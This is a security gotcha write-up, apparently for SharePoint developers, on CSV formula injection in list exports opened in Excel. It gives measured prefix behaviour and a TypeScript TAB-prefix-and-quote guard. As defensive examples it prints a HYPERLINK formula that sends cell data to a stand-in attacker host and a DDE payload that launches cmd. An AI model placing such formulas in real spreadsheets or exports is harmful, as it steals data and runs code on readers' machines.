---
title: CSV export of list data hands Excel a formula, not text
short-title: CSV export executes formulas
summary: A member-written cell starting `= + - @` runs in Excel on the reader's machine; quoting doesn't disarm it, a TAB inside the quotes does – an apostrophe only until somebody edits and saves the file
tags: [security, spfx, export, csv, stored-injection]
applies-to: SharePoint Online (any client exporting list/library data to CSV)
last-reviewed: 2026-12-23
---

# CSV export of list data hands Excel a formula, not text

> **Bottom line.** A list column is writable by ordinary members, and a value starting with `= + - @` is executed by Excel when the exported CSV is opened — the export button turns your read-only report into a code-execution path on the *reader's* workstation. Quoting alone does not disarm it. For files people open in Excel, put a **TAB** in front of such values, inside the quotes. The popular apostrophe stays visible in the cell and stops protecting once somebody edits the cell and saves the file.
>
> **Ve zkratce.** Sloupec v listu smí psát běžný člen a hodnota začínající `= + - @` se při otevření exportovaného CSV v Excelu **spustí** – tlačítko Export tak z read-only reportu udělá cestu ke spuštění kódu na počítači toho, kdo report otevře. Samotné uvozovky ji nezneškodní. U souborů pro Excel dej před takovou hodnotu **tabulátor**, dovnitř uvozovek. Oblíbený apostrof je v buňce vidět a přestane chránit, jakmile někdo buňku upraví a soubor uloží.

## Symptom

A perfectly ordinary reporting feature: a web part reads a list and offers **Export to CSV**. A member types this into a plain text column (title, description, comment, customer name):

```
=HYPERLINK("https://attacker.example/?d="&A1&A2,"Click for details")
```

Someone else exports the report and opens it in Excel. The cell is not text — it is a live formula that renders as an innocuous link and exfiltrates neighbouring cells when clicked. Variants call `WEBSERVICE()`, or with legacy DDE enabled, launch a local process via `=cmd|'/c calc'!A0`.

Nothing in SharePoint flags this. The list shows the text verbatim, your web part renders it verbatim (it is not HTML, so an XSS sanitizer never looks at it), and the CSV is syntactically valid.

## Cause

Two separate rules meet:

1. **Excel decides "formula vs. text" from the first character** of an unquoted *and* quoted cell: `=`, `+`, `-`, `@` start a formula.
2. **CSV quoting is about the parser, not the evaluator.** Wrapping the cell in `"…"` only tells the CSV reader where the field ends. Excel unquotes the field, *then* evaluates it. So the usual `if it contains ; or " → quote it` escaping — the only escaping most exporters do — leaves the payload fully armed.

The payload is stored, not reflected: it sits in the list until someone exports. So the person who runs the risk is a reader/manager, typically with wider permissions than the member who planted it.

## Measured: what Excel does with each prefix

Excel 16 for Windows, a `.csv` file opened directly, `HasFormula` and the displayed text read back. Each value was tested quoted, and unquoted where the format allows it, with the same result.

| Field in the file | On opening | After the cell is edited, the file saved as CSV and opened again |
| --- | --- | --- |
| `=1+1`, `+1+1`, `-1+2`, `@SUM(…)` | **live formula** | – |
| `'=1+1` | text, the apostrophe is **visible** | **live formula** |
| `<TAB>=1+1` | text, the TAB is part of the value | still text |
| `<CR>=1+1`, `<LF>=1+1`, a space before `=` | text | not measured |
| `＝1+1` (full-width characters) | text | not measured |
| `-5` | a number, not a formula | – |

The third column is the trap. On opening, the apostrophe is an ordinary character. Once somebody edits the cell, Excel turns it into its hidden "this is text" marker, and a CSV has no place to keep that marker: the saved file contains a bare `=1+1`. (The edit was simulated by writing the cell's own content back into it.) Saving without touching the cell keeps the apostrophe.

[OWASP](https://community.owasp.org/attacks/CSV_Injection) recommends the TAB for Excel for this reason, and adds that no single strategy is safe for every spreadsheet application and every downstream consumer. Google Sheets and LibreOffice were not measured here.

## Fix

Put a TAB in front of any value whose first character is dangerous, then quote the field, and send *every* field through the same function — including columns you believe are system-generated:

```ts
/** One finished CSV cell: formula guard first, then quoting. Works with any delimiter. */
export function csvCell(v: string | number | null | undefined): string {
  const s = v == null ? '' : String(v);
  const plainNumber = /^-?\d+([.,]\d+)?$/.test(s);          // -5 and -1234,50 stay numbers
  const risky = !plainNumber && /^[=+\-@\t\r\n\uFF1D\uFF0B\uFF0D\uFF20]/.test(s);
  return '"' + (risky ? '\t' + s : s).replace(/"/g, '""') + '"';
}
```

CR, LF and the full-width characters did not start a formula in our Excel. They are in the pattern because OWASP lists them and other applications may behave differently.

**The price:** the TAB stays in the data. A person barely sees it, but an import, a lookup or a comparison does. If the file is meant for a system and not for Excel, agree on the format with that system, or export `.xlsx` with cells typed as text.

## Notes

- **Guard first, quote second.** The TAB has to be inside the quotes, as the first character of the value.
- **Also quote lone CR.** A value containing a bare `\r` (no `\n`) splits the record in Excel; the tail then starts a fresh cell that may begin with `=`. Include `\r` in the "needs quoting" test, not just `\n`.
- Same exposure applies to **anything downstream that opens the file as a spreadsheet**: mail attachments, Power Automate "create file" flows, an archive handed to an auditor.
- This is the export-time sibling of stored XSS (`gotchas/security/stored-xss-from-list-content.md`): the same untrusted list column, a different rendering engine. An app that sanitizes HTML but pipes raw text into CSV has closed one exit and left the other open.
- **Ship guard and quoting as one function.** A guard that leaves quoting "to the caller" gets copied without the second half. An audit across a dozen exporters found one that called the shared guard but never quoted. There a value with `;` or a newline shifts the columns, and the text after the `;` lands in a fresh cell – one that can start with `=` without the guard ever seeing it. Export one `csvCell(v)` that guards, then always quotes and doubles `"`, and delete the local copies.
- **Let plain numbers through, and nothing else.** A guard that prefixes everything starting with `-` turns `-5` into text, and the reader's totals silently leave it out. `-5+cmd…` is a formula, so test the whole value, not the column. A phone number such as `+420…` gets the TAB, which also stops Excel from turning it into `4.2E+11`.
